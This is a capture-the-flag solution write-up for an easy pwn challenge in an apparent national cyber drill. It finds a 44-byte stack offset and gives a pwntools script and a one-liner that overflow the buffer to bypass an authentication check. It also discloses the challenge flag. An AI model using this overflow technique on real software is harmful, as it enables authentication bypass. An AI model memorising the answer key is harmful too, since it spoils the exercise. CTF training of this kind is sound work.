# Solution — 07-pwn / easy

**Given to you:** `problem/07-pwn/easy/` → `problem.md`, `pwn1`

### Step 1 — Copy the provided binary into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
cp problem/07-pwn/easy/pwn1 lab/workspace/
```

### Step 2 — Start the lab and open a shell inside it

**Command**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace
chmod +x pwn1
```

### Step 3 — Check the binary's protections (checksec)

**Command**
```bash
checksec --file=pwn1
```

**Expected output**
```
No canary found   NX enabled   No PIE
```
No stack canary → we can overflow a local variable freely.

### Step 4 — Find the offset to `authed` (objdump)

**Command**
```bash
objdump -d pwn1 | grep -A20 '<main>:' | grep -iE 'lea.*rbp|DWORD PTR .rbp'
```

**Expected output**
```
40120d:	48 8d 45 d0          	lea    -0x30(%rbp),%rax
```
`buf` is at `rbp-0x30`; `authed` is at `rbp-0x4`. The distance is
`0x30 - 0x4 = 0x2c = 44` bytes.

### Step 5 — Exploit with pwntools

Save as `solve.py`:
```python
from pwn import *
context.log_level = "error"
p = process("./pwn1")
p.sendline(b"A"*44 + b"\x01")        # fill buf, then set authed non-zero
print(p.recvall(timeout=2).decode(errors="replace"))
```

**Command**
```bash
python3 solve.py | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{st4ck_sm4sh_4uth_byp4ss}
```

### Step 6 — (Alternative) One-liner without pwntools

**Command**
```bash
python3 -c "import sys; sys.stdout.buffer.write(b'A'*44 + b'\x01')" | ./pwn1 | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{st4ck_sm4sh_4uth_byp4ss}
```

### Flag

```
NCD2026{st4ck_sm4sh_4uth_byp4ss}
```
